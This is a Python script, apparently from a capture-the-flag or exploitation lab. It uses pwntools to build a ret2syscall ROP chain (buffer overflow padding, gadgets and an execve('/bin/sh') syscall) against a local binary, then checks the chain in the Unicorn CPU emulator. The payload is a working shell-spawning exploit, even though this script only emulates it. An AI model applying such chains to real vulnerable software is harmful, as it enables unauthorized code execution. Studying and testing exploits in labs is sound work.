#!/usr/bin/env python3
"""Emulate the ret2syscall control flow with Unicorn on non-Linux hosts.

This verifies the ROP chain and execve register state. It does not execute a
Linux kernel or create a real shell, so it is not a substitute for Linux testing.
"""
from pathlib import Path

from pwn import ELF, ROP, context, flat
from unicorn import Uc, UC_ARCH_X86, UC_HOOK_CODE, UC_MODE_32, UcError
from unicorn.x86_const import (
    UC_X86_REG_EAX,
    UC_X86_REG_EBP,
    UC_X86_REG_EBX,
    UC_X86_REG_ECX,
    UC_X86_REG_EDX,
    UC_X86_REG_EIP,
    UC_X86_REG_ESP,
)

context.log_level = "error"
BASE = Path(__file__).resolve().parent
elf = ELF(str(BASE / "rop"), checksec=False)
context.binary = elf
rop = ROP(elf)

OFFSET = 112
pop_eax = rop.find_gadget(["pop eax", "ret"]).address
pop_edx_ecx_ebx = rop.find_gadget(["pop edx", "pop ecx", "pop ebx", "ret"]).address
int_0x80 = next(elf.search(b"\xcd\x80", executable=True))
binsh = next(elf.search(b"/bin/sh\x00"))
payload = flat(
    b"A" * OFFSET,
    pop_eax, 11,
    pop_edx_ecx_ebx, 0, 0, binsh,
    int_0x80,
)

uc = Uc(UC_ARCH_X86, UC_MODE_32)
mapped_pages = set()
for segment in elf.segments:
    header = segment.header
    if header.p_type != "PT_LOAD":
        continue
    start = header.p_vaddr & ~0xFFF
    end = (header.p_vaddr + header.p_memsz + 0xFFF) & ~0xFFF
    for page in range(start, end, 0x1000):
        if page not in mapped_pages:
            uc.mem_map(page, 0x1000)
            mapped_pages.add(page)
    uc.mem_write(header.p_vaddr, segment.data())

STACK_BASE = 0xFF000000
STACK_SIZE = 0x200000
uc.mem_map(STACK_BASE, STACK_SIZE)
# Linux enters main with ESP % 16 == 12. After push ebp and the function's
# stack alignment, the supplied binary has the documented 112-byte offset.
stack_top = STACK_BASE + STACK_SIZE - 0x1000 + 0xC
uc.reg_write(UC_X86_REG_ESP, stack_top)
uc.reg_write(UC_X86_REG_EBP, 0)
uc.mem_write(stack_top, flat(0xDEADBEEF))

main = elf.symbols["main"]
gets = elf.symbols["gets"]
puts = elf.symbols["puts"]
setvbuf = elf.symbols["setvbuf"]
result = {}


def read_u32(address):
    return int.from_bytes(uc.mem_read(address, 4), "little")


def simulate_ret():
    esp = uc.reg_read(UC_X86_REG_ESP)
    uc.reg_write(UC_X86_REG_EIP, read_u32(esp))
    uc.reg_write(UC_X86_REG_ESP, esp + 4)


def hook_code(uc, address, size, user_data):
    result.setdefault("trace", []).append(address)
    result["trace"] = result["trace"][-32:]
    if address == gets:
        esp = uc.reg_read(UC_X86_REG_ESP)
        destination = read_u32(esp + 4)
        uc.mem_write(destination, payload + b"\x00")
        result["gets_destination"] = destination
        simulate_ret()
    elif address in (puts, setvbuf):
        uc.reg_write(UC_X86_REG_EAX, 0)
        simulate_ret()
    elif address == int_0x80:
        for name, register in [
            ("eax", UC_X86_REG_EAX),
            ("ebx", UC_X86_REG_EBX),
            ("ecx", UC_X86_REG_ECX),
            ("edx", UC_X86_REG_EDX),
            ("eip", UC_X86_REG_EIP),
        ]:
            result[name] = uc.reg_read(register)
        result["string"] = bytes(uc.mem_read(result["ebx"], 8))
        uc.emu_stop()


uc.hook_add(UC_HOOK_CODE, hook_code)
try:
    uc.emu_start(main, 0xFFFFFFFF, count=10000)
except UcError as error:
    raise SystemExit(
        "Emulation failed: %s; eip=%#x esp=%#x; trace=%s" % (
            error,
            uc.reg_read(UC_X86_REG_EIP),
            uc.reg_read(UC_X86_REG_ESP),
            [hex(item) for item in result.get("trace", [])],
        )
    )

expected = {
    "eax": 11,
    "ebx": binsh,
    "ecx": 0,
    "edx": 0,
    "eip": int_0x80,
    "string": b"/bin/sh\x00",
}
for key, value in expected.items():
    assert result.get(key) == value, (key, result.get(key), value)

print("Unicorn reached int 0x80 through the complete ROP chain.")
print("gets destination: %#x" % result["gets_destination"])
for key in ("eax", "ebx", "ecx", "edx", "eip"):
    print("%s = %#x" % (key, result[key]))
print("memory[ebx] = %r" % result["string"])
print("CPU emulation passed; real Linux execve/shell validation is still required.")
